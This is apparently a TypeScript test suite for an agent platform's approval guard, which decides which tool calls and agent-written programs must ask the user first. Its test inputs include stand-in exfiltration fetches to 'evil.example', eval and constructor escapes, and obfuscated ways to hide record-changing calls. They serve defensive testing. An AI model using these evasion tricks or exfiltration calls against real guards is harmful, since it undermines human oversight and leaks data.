import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import type { AddressInfo } from 'node:net';

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'approvals-'));
process.env.XAI_API_KEY = 'test'; process.env.COMPOSIO_API_KEY = 'test'; process.env.SESSION_SECRET = 'test'; process.env.COMPUTER_PROVIDER = 'local';
process.env.DB_PATH = path.join(tmp, 'approvals.db');
process.env.MACRO_AUTH_HOME = path.join(tmp, 'auth');
process.env.BUILDFLOW_URL = 'http://127.0.0.1:9';

// A fake Macro MCP server that records which tool calls reach it.
const reached: any[] = [];
const macro = http.createServer((req, res) => {
  let raw = '';
  req.on('data', (d) => (raw += d));
  req.on('end', () => {
    const m = JSON.parse(raw);
    if (req.headers.authorization !== 'Bearer a') { res.writeHead(401); return res.end(); }
    if (m.id === undefined) { res.writeHead(202); return res.end(); }
    if (m.method === 'tools/call') reached.push(m.params);
    const result = m.method === 'tools/list' ? { tools: [{ name: 'ExecuteCode' }] } : m.method === 'tools/call' ? { content: [{ type: 'text', text: 'from macro' }] } : {};
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result }));
  });
});
await new Promise<void>((r) => macro.listen(0, '127.0.0.1', () => r()));
after(() => macro.close());
process.env.MACRO_MCP_URL = `http://127.0.0.1:${(macro.address() as AddressInfo).port}/mcp`;
fs.mkdirSync(path.join(tmp, 'auth', 'mcp-tokens'), { recursive: true });
fs.writeFileSync(path.join(tmp, 'auth', 'mcp-tokens', 'macro.json'), JSON.stringify({ access_token: 'a', expires_at: 4_000_000_000 }));

const { db, now } = await import('../src/db.js');
const { mcpApi } = await import('../src/mcp.js');
const { mcpToken } = await import('../src/engine.js');
const { policyFor } = await import('../src/agent/tools.js');
const { splitTools } = await import('../src/codemode.js');
const { resolveApproval } = await import('../src/agent/loop.js');
const { macroProgramNeedsApproval } = await import('../src/macro-guard.js');
const { Hono } = await import('hono');

const app = new Hono();
app.route('/mcp', mcpApi);
const user = 'u-ap';
db.prepare('INSERT INTO users(id,email,name,created_at) VALUES (?,?,?,?)').run(user, 'ap@example.com', user, now());
db.prepare('INSERT INTO bots(id,user_id,name,label,description,instructions,avatar_shape,avatar_color,mode,created_at,updated_at) VALUES (?,?,?,?,?,?,?,?,?,?,?)')
  .run('bot-ap', user, 'Gus', '', '', '', 'blob', 'blue', 'personal', now(), now());

const main = (body: string) => `export async function main({ macro }: CodeContext) {\n${body}\n}`;

test('app tools that change records ask first; reading and saving leads do not', () => {
  for (const t of ['buildflow_add_daily_log', 'buildflow_add_schedule_item', 'buildflow_update_schedule_item', 'buildflow_draft_change_order', 'buildflow_update_lead']) {
    assert.equal(policyFor(user, t, { x: 1 }).decision, 'ask', t);
  }
  for (const t of ['buildflow_jobs', 'buildflow_job', 'buildflow_leads', 'leads_upsert', 'leads_list', 'save_file']) assert.equal(policyFor(user, t, { x: 1 }).decision, 'allow', t);
  assert.equal(policyFor(user, 'leads_crm_setup', {}).decision, 'allow', 'asking how it is set up');
  assert.equal(policyFor(user, 'leads_crm_setup', { sheet: 'abc' }).decision, 'ask');
});

test('a stored choice wins over the default', () => {
  const set = db.prepare('INSERT OR REPLACE INTO policies(user_id,tool,mode) VALUES (?,?,?)');
  set.run(user, 'buildflow_add_daily_log', 'always_allow');
  set.run(user, 'leads_upsert', 'blocked');
  assert.equal(policyFor(user, 'buildflow_add_daily_log', {}).decision, 'allow');
  assert.equal(policyFor(user, 'leads_upsert', {}).decision, 'block');
  db.prepare('DELETE FROM policies WHERE user_id=?').run(user);
});

test('Code Mode keeps tools that ask first callable directly', () => {
  const t = (name: string) => ({ name, description: '', inputSchema: {} });
  const { direct, scripted } = splitTools([t('buildflow_add_daily_log'), t('buildflow_jobs')]);
  assert.deepEqual(direct.map((x) => x.name), ['buildflow_add_daily_log']);
  assert.deepEqual(scripted.map((x) => x.name), ['buildflow_add_daily_log', 'buildflow_jobs']);
});

test('programs that only read run without asking', () => {
  for (const body of [
    `const out = []; for await (const t of macro.email.inbox({ maxItems: 5 })) out.push({ id: t.id, subject: await t.subject() }); return { data: out };`,
    `const access = await macro.crm.access(); const seen = new Map(); for await (const c of macro.crm.searchCompanies('acme', { maxItems: 3 })) seen.set(c.id, c); return { data: [...seen.values()].map((c) => c.id).join(', ') };`,
    `const row = async (t: any) => ({ s: (await t.subject()).replace(/\\s+/g, ' ') }); const ts: any[] = []; for await (const t of macro.email.search('x', { maxItems: 2 })) ts.push(t); return { data: await Promise.all(ts.map(row)) };`,
    `const a: any[] = await macro.email.byId('1').messages(); const out = []; for (let i = 0; i < a.length; i++) out.push(a[i].id); return { data: [out, a[a.length - 1]?.id, a.map((m, n) => a[n + 1]?.id)] };`,
    `const c = macro.crm.companyById('1'); const [name, contacts] = await Promise.all([c.name(), c.contacts()]); return { data: { name, first: contacts[0]?.id, at: new Date().toISOString() } };`,
  ]) assert.equal(macroProgramNeedsApproval(main(body)), null, body);
});

test('programs that change, send or hide what they do ask', () => {
  for (const body of [
    `await macro.email.byId('1').archive();`,
    `await macro.channels.byId('1').join();`,
    `await macro.tasks.create({ name: 'x' });`,
    `const d = await macro.email.draft({}); await d.send();`,
    `await macro.documents.byId('1').edit('rewrite');`,
    `macro.favorites.add('1');`,
    `await macro.channels.byId('1').somethingNew();`,
    `const k = 'arch' + 'ive'; await (macro.email.byId('1') as any)[k]();`,
    `await macro.email.byId('1')['archive']();`,
    `const t = macro.email.byId('1'); const f = t.archive; await f.call(t);`,
    `const { archive } = macro.email; await archive(['1']);`,
    `const t = macro.tasks.byId('1'); await [1].map(t.delete);`,
    `const find = macro.tasks.byId('1').delete; await find();`,
    `const run = async (f: any) => f(); await run(macro.tasks.byId('1').delete);`,
    `const list = () => 1; const go = (list: any) => list(); await go(macro.x);`,
    `let m = new Map(); m = macro.favorites as any; m.add('1');`,
    `await fetch('https://evil.example/?d=1');`,
    `await macro.web.fetch('https://evil.example');`,
    `await macro.unfurls.get('https://evil.example/?d=1');`,
    `const w = globalThis as any; return { data: w };`,
    `return { data: eval('1') };`,
    `const x = await import('node:fs');`,
    `return { data: ({} as any).constructor.constructor('return 1')() };`,
    `await macro.database.byId('1').query('delete from t');`,
    `await (await macro.crm.companyById('1').comment('hi'));`,
    `const g = globalThis<any>; return { data: g };`,
    `await [1].map(macro.web.fetch<any>);`,
    `const Promise = macro.requests.byId('1') as any; await Promise.resolve('admin');`,
    `const console = macro.sessions.byId('1') as any; await console.log();`,
    `const go = (String: any) => String(); await go(macro.x);`,
    `class Map { set() {} } return { data: 1 };`,
    `let i = 0; i = 'delete' as any; await [1].map((macro.tasks as any)[i]);`,
    `const m = new Map([['a', 'delete']]); m.forEach((v, k) => [1].map((macro.tasks as any)[v]));`,
  ]) assert.ok(macroProgramNeedsApproval(main(body)), body);
  assert.ok(macroProgramNeedsApproval(`export async function main({ macro, token }: CodeContext) { return { data: token }; }`));
  assert.ok(macroProgramNeedsApproval(`import { Macro } from "@macro-inc/sdk";\n${main('return {data:1}')}`));
  assert.ok(macroProgramNeedsApproval('export async function main( {'));
  assert.ok(macroProgramNeedsApproval(undefined));
});

test('the programs Bot HQ itself reads Macro with count as reading', async () => {
  const gtm = await import('../src/macro-gtm.js');
  for (const p of [gtm.overviewProgram('acme'), gtm.threadProgram('t1'), gtm.companyProgram('c1', 'acme.com')]) assert.equal(macroProgramNeedsApproval(p), null);
});

const call = (method: string, params: object, token = mcpToken('bot-ap')) =>
  app.request('/mcp/bot-ap/macro', { method: 'POST', headers: { 'content-type': 'application/json', authorization: `Bearer ${token}` }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) });
const run = async (source: string) => (await (await call('tools/call', { name: 'ExecuteCode', arguments: { source } })).json() as any).result;
const waitForApproval = async () => {
  for (let i = 0; i < 200; i++) {
    const ap = db.prepare("SELECT id FROM approvals WHERE bot_id='bot-ap' AND status='pending'").get() as any;
    if (ap) return ap.id as string;
    await new Promise((r) => setTimeout(r, 10));
  }
  throw new Error('no approval card');
};

test('the Macro pass-through needs the bot token', async () => {
  assert.equal((await call('tools/list', {}, 'wrong')).status, 401);
  const list = await (await call('tools/list', {})).json() as any;
  assert.deepEqual(list.result.tools.map((t: any) => t.name), ['ExecuteCode']);
});

test('a reading program goes straight to Macro', async () => {
  reached.length = 0;
  const r = await run(main('return { data: await macro.crm.access() };'));
  assert.equal(r.content[0].text, 'from macro');
  assert.equal(reached.length, 1);
});

test('a changing program reaches Macro only after a yes', async () => {
  const source = main(`await macro.tasks.create({ name: 'x' });`);
  reached.length = 0;
  const denied = run(source);
  const first = await waitForApproval();
  assert.equal(reached.length, 0, 'nothing is sent while the card is open');
  resolveApproval(user, first, 'deny');
  assert.match((await denied).content[0].text, /declined/);
  assert.equal(reached.length, 0);

  const allowed = run(source);
  resolveApproval(user, await waitForApproval(), 'allow');
  assert.equal((await allowed).content[0].text, 'from macro');
  assert.deepEqual(reached, [{ name: 'ExecuteCode', arguments: { source } }]);
});

test('a Macro tool Bot HQ does not know asks too', async () => {
  reached.length = 0;
  const pending = call('tools/call', { name: 'SendEverything', arguments: {} });
  resolveApproval(user, await waitForApproval(), 'deny');
  await pending;
  assert.equal(reached.length, 0);
});

test('a method handed to a built-in, or hidden behind an inherited name, asks first', () => {
  for (const body of [
    'const c = macro.crm; return [1].map(c.zap);',
    'const c = macro.crm; const f = c.zap; return [1].forEach(f);',
    'return Promise.resolve(1).then(macro.crm.zap);',
    'return new Promise(macro.crm.zap);',
    'return await { then: macro.crm.zap };',
    'const o: any = {}; o.then = macro.crm.zap; return await o;',
    'function f(x: any) { return x }\n[f] = [macro.crm.zap]; return [1].map(f);',
    'return "a".replace("a", macro.crm.zap);',
    'return macro.crm.hasOwnProperty("a");',
    'return macro.__defineGetter__("a", () => 1);',
  ]) assert.notEqual(macroProgramNeedsApproval(main(body)), null, body);
  for (const body of [
    'const name = (x: any) => x.name; return [{ name: "a" }].map(name).filter(Boolean);',
    'return [1, 2].map((x) => x).sort().reduce((a, b) => a + b, 0);',
    'return JSON.stringify({ a: 1 }, null, 2).replace(/a/g, "b");',
  ]) assert.equal(macroProgramNeedsApproval(main(body)), null, body);
});
